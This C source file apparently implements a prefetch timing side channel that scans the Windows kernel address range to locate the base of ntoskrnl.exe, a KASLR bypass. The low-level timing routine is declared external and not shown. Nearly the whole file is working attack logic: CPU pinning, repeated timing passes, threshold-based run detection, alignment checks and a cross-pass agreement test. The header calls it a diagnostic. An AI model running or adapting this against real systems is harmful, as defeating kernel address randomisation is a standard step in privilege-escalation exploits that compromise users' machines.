/* Prefetch timing diagnostic. A stable timing candidate is not proof that the
   address is the base of ntoskrnl.exe. Build for MSVC x64. */
#define NOMINMAX
#include <Windows.h>
#include <stdint.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>

#define LOW_KERNEL_BASE  0xfffff80000000000ULL
#define HIGH_KERNEL_BASE 0xfffff80800000000ULL
#define MIB              0x100000ULL
#define ADDRESS_STEP     0x100000ULL
#define KERNEL_ALIGNMENT 0x200000ULL
#define ADDRESS_COUNT    ((HIGH_KERNEL_BASE - LOW_KERNEL_BASE) / ADDRESS_STEP)
#define SAMPLES          64
#define PASSES           3
#define MAX_ATTEMPTS     5
#define MIN_RUN_STEPS    2
#define MAX_RUN_MIB      64
#define MAX_SLOW_GAP_MIB 2
#define MAX_SLOW_GAP_STEPS ((MAX_SLOW_GAP_MIB * MIB) / ADDRESS_STEP)
#define RUN_MIB(run)     ((size_t)((run).length * ADDRESS_STEP / MIB))

typedef struct Run {
    size_t start;
    size_t length;
} Run;

static uint64_t speeds[PASSES][ADDRESS_COUNT];
static Run runs[ADDRESS_COUNT];
static Run oversized[PASSES * ADDRESS_COUNT];

extern unsigned int sideChannel(void* address);

static uint64_t minimum_speed(const uint64_t* speed) {
    size_t i;
    uint64_t minimum = UINT64_MAX;
    for (i = 0; i < ADDRESS_COUNT; ++i)
        if (speed[i] < minimum) minimum = speed[i];
    return minimum;
}

static int compare_runs(const void* left, const void* right) {
    const Run* a = (const Run*)left;
    const Run* b = (const Run*)right;
    if (a->length != b->length) return a->length > b->length ? -1 : 1;
    if (a->start != b->start) return a->start < b->start ? -1 : 1;
    return 0;
}

static size_t find_runs(const uint64_t* speed, uint64_t threshold, size_t max_slow_gap) {
    size_t i = 0, count = 0;
    while (i < ADDRESS_COUNT) {
        size_t start;
        if (speed[i] > threshold) { ++i; continue; }
        start = i;
        do { ++i; } while (i < ADDRESS_COUNT && speed[i] <= threshold);
        if (count && start - (runs[count - 1].start + runs[count - 1].length) <= max_slow_gap)
            runs[count - 1].length = i - runs[count - 1].start;
        else {
            runs[count].start = start;
            runs[count].length = i - start;
            ++count;
        }
    }
    qsort(runs, count, sizeof(runs[0]), compare_runs);
    return count;
}

static int overlaps(const Run* a, const Run* b) {
    return a->start < b->start + b->length && b->start < a->start + a->length;
}

static uint64_t select_strict(unsigned pass, int* oversize) {
    const uint64_t* speed = speeds[pass];
    uint64_t minimum = minimum_speed(speed);
    uint64_t threshold = minimum + minimum / 8;
    size_t count = find_runs(speed, threshold, 0);
    Run longest = count ? runs[0] : (Run) { 0, 0 };
    uint64_t start = LOW_KERNEL_BASE + longest.start * ADDRESS_STEP;
    *oversize = count && RUN_MIB(longest) > MAX_RUN_MIB;
    printf("Pass %u: min=%llu threshold=%llu strict longest=%zu MiB at 0x%016llx\n",
        pass + 1, (unsigned long long)minimum,
        (unsigned long long)threshold, RUN_MIB(longest),
        (unsigned long long)start);
    if (!count || longest.length < MIN_RUN_STEPS || *oversize ||
        (start & (KERNEL_ALIGNMENT - 1)) != 0) {
        printf("Strict candidate rejected.");
        return 0;
    }
    printf("Strict candidate: 0x%016llx\n", (unsigned long long)start);
    return start;
}

static uint64_t select_fallback(unsigned pass, size_t oversized_count) {
    const uint64_t* speed = speeds[pass];
    uint64_t minimum = minimum_speed(speed);
    uint64_t threshold = minimum + minimum / 8;
    size_t run_count = find_runs(speed, threshold, MAX_SLOW_GAP_STEPS);
    size_t i, j;
    Run longest = run_count ? runs[0] : (Run) { 0, 0 };
    Run selected = { 0, 0 };
    uint64_t selected_address = 0;

    for (i = 0; i < run_count; ++i) {
        int excluded = 0;
        uint64_t run_start = LOW_KERNEL_BASE + runs[i].start * ADDRESS_STEP;
        uint64_t run_end = run_start + runs[i].length * ADDRESS_STEP;
        uint64_t aligned_start = (run_start + KERNEL_ALIGNMENT - 1) & ~(KERNEL_ALIGNMENT - 1);
        if (runs[i].length < MIN_RUN_STEPS || RUN_MIB(runs[i]) > MAX_RUN_MIB) continue;
        if (aligned_start >= run_end) continue;
        for (j = 0; j < oversized_count; ++j)
            if (overlaps(&runs[i], &oversized[j])) { excluded = 1; break; }
        if (!excluded) { selected = runs[i]; selected_address = aligned_start; break; }
    }

    printf("Fallback pass %u: merged longest=%zu MiB at 0x%016llx\n", pass + 1, RUN_MIB(longest), (unsigned long long)(LOW_KERNEL_BASE + longest.start * ADDRESS_STEP));
    if (!selected.length) {
        printf("No aligned candidate with a run of 2..64 MiB.");
        return 0;
    }

    printf("Unverified candidate: 0x%016llx (measured run from 0x%016llx, %zu MiB)\n", (unsigned long long)selected_address, (unsigned long long)(LOW_KERNEL_BASE + selected.start * ADDRESS_STEP), RUN_MIB(selected));
    return selected_address;
}

int main(void) {
    DWORD_PTR old_mask = SetThreadAffinityMask(GetCurrentThread(), (DWORD_PTR)1);
    uint64_t candidates[PASSES] = { 0 };
    int strict_oversize[PASSES] = { 0 };
    size_t oversized_count;
    unsigned attempt, pass, sample;
    size_t i, j, count;

    if (!old_mask) printf("Warning: CPU affinity failed; timing may vary with migration.");
    printf("Scanning %zu addresses, %u samples each, %u consecutive passes per attempt.\n", (size_t)ADDRESS_COUNT, SAMPLES, PASSES);

    for (attempt = 1; attempt <= MAX_ATTEMPTS; ++attempt) {
        printf("\nAttempt %u/%u\n", attempt, MAX_ATTEMPTS);
        oversized_count = 0;
        for (pass = 0; pass < PASSES; ++pass) {
            Sleep(500);
            for (i = 0; i < ADDRESS_COUNT; ++i) {
                uint64_t best = UINT64_MAX;
                uint64_t address = LOW_KERNEL_BASE + i * ADDRESS_STEP;
                for (sample = 0; sample < SAMPLES; ++sample) {
                    uint64_t time = sideChannel((void*)(uintptr_t)address);
                    if (time < best) best = time;
                }
                speeds[pass][i] = best;
            }
        }

        for (pass = 0; pass < PASSES; ++pass)
            candidates[pass] = select_strict(pass, &strict_oversize[pass]);

        if (candidates[0] && candidates[0] == candidates[1] && candidates[1] == candidates[2]) {
            printf("[+] Strict timing candidate: 0x%016llx (3/3 passes)\n", (unsigned long long)candidates[0]);
            if (old_mask) SetThreadAffinityMask(GetCurrentThread(), old_mask);
            return 0;
        }

        if (!strict_oversize[0] || !strict_oversize[1] || !strict_oversize[2]) {
            printf("[i] Strict candidates did not agree; retrying.");
            continue;
        }

        printf("[i] All strict passes rejected an oversized region; running fallback diagnostic.");
        /* Reject fragments of any oversized region seen in any pass. */
        for (pass = 0; pass < PASSES; ++pass) {
            uint64_t minimum = minimum_speed(speeds[pass]);
            count = find_runs(speeds[pass], minimum + minimum / 8, MAX_SLOW_GAP_STEPS);
            for (j = 0; j < count; ++j)
                if (RUN_MIB(runs[j]) > MAX_RUN_MIB) oversized[oversized_count++] = runs[j];
        }

        for (pass = 0; pass < PASSES; ++pass) candidates[pass] = select_fallback(pass, oversized_count);
        if (candidates[0] && candidates[0] == candidates[1] && candidates[1] == candidates[2]) {
            printf("[+] Stable candidate: 0x%016llx (3/3 passes)\n", (unsigned long long)candidates[0]);
            if (old_mask) SetThreadAffinityMask(GetCurrentThread(), old_mask);
            return 0;
        }

        printf("[i] Fallback candidates did not agree... Retrying.");
    }

    printf("[-] No stable candidate found after %u attempts.\n", MAX_ATTEMPTS);

    if (old_mask) SetThreadAffinityMask(GetCurrentThread(), old_mask);
    return 1;
}
